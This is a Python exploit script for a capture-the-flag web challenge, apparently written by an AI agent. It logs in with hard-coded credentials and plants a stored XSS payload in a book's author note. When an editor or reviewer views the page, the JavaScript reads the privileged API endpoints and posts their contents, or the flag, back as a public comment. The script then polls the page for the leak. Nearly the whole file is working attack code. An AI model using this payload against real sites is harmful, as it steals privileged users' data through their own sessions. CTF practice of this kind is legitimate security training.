#!/usr/bin/env python3
import re
import time
from pathlib import Path
from urllib.parse import urljoin

import requests

BASE = "http://chal2.teagod.tech:3000/"
USER = "cx6cd5df0dc54a"
PW = "Pw!4a0bc3cf10cf272f"
BID = "14"
OUT = Path(__file__).with_suffix("").parent / "editor_config_xss_pages"
OUT.mkdir(exist_ok=True)


def save(name, resp):
    (OUT / f"{name}.html").write_text(resp.text, encoding="utf-8", errors="replace")
    print(f"\n=== {name} {resp.status_code} {resp.url} ===")
    flags = re.findall(r"NHNC\{[^}]+\}", resp.text)
    if flags:
        print("FLAGS " + " ".join(flags))
    idx = resp.text.find('<section class="comments"')
    print((resp.text[idx:idx+5000] if idx != -1 else resp.text[:1800]).replace("\n", "\\n"))


def main():
    s = requests.Session()
    s.post(urljoin(BASE, "/login"), data={"username": USER, "password": PW}, timeout=10)
    js = (
        "(()=>{let P=['/api/me','/api/editor/config','/api/editor/reviews'];"
        "Promise.all(P.map(u=>fetch(u).then(r=>r.text()).catch(e=>'ERR '+u+' '+e))).then(a=>{"
        "let t=a.join('\\n---\\n');let m=t.match(/NHNC\\{[^}]+\\}/);let c=m?m[0]:('CFG:'+t.slice(0,470));"
        "fetch('/api/books/14/comments',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({content:c})})"
        "})})()"
    )
    payload = f"<img src=x onerror=\"{js}\">"
    data = {
        "title": "Codex editor config xss",
        "summary": "editor config callback",
        "author_note": payload,
        "content": "body",
    }
    save("edit", s.post(urljoin(BASE, f"/books/{BID}/edit"), data=data, timeout=10, allow_redirects=True))
    save("submit_review", s.post(urljoin(BASE, f"/books/{BID}/submit-review"), timeout=10, allow_redirects=True))
    for i in range(35):
        r = s.get(urljoin(BASE, f"/books/{BID}"), timeout=10)
        save(f"detail_{i}", r)
        comments = r.text[r.text.find('<section class="comments"'):]
        if "NHNC{" in comments or "CFG:" in comments:
            return
        time.sleep(3)


if __name__ == "__main__":
    main()
